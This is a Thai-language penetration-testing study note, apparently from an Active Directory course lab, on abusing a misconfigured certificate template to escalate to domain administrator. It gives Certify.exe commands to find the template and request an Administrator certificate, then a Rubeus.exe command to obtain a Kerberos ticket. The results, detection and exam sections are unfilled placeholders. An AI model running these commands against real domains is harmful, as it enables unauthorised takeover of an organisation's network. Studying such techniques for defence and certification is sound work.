## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- Domain Privilege Escalation
- Cross Trust Attacks

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] **สิทธิ์ที่ต้องมี**: Domain User ทั่วไป (ไม่ต้องเป็น Admin)

- [ ] **เครื่องมือที่ต้องมี**: Certify.exe, Rubeus.exe

- [ ] **ข้อมูลที่ต้องรู้ล่วงหน้า**:
	- ชื่อ CA Server
	- ชื่อ Template ที่มีช่องโหว่
	- Template นั้นต้องมีครบ 3 อย่าง คือ เปิดให้ User ทั่วไปขอได้, ไม่ต้องรอ Admin อนุมัติ, และเปิด ENROLLEE_SUPPLIES_SUBJECT

---
## ⚔️ คำสั่งโจมตี (Attack Command)

**วิธีที่: [[Certify.exe]]**

1.หา Template ที่มีช่องโหว่
```powershell
Certify.exe find /enrolleeSuppliesSubject
```

2.ขอ Certificate ในชื่อ Administrator
```powershell
Certify.exe request /ca:mcorp-dc.moneycorp.local\moneycorp-MCORP-DC-CA /template:"HTTPSCertificates" /altname:administrator
```

วิธีที่ 3: เอา Certificate ไปแลก Kerberos Ticket
```powershell
Rubeus.exe asktgt /user:administrator /certificate:esc1.pfx /password:SecretPass@123 
```

---
## ✅ ผลลัพธ์ที่ได้ (What You Get)

- xxx
- xxx
- xxx

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- xxx
- xxx
## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes - optional)

- xxx
- xx

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- xxx
- xxx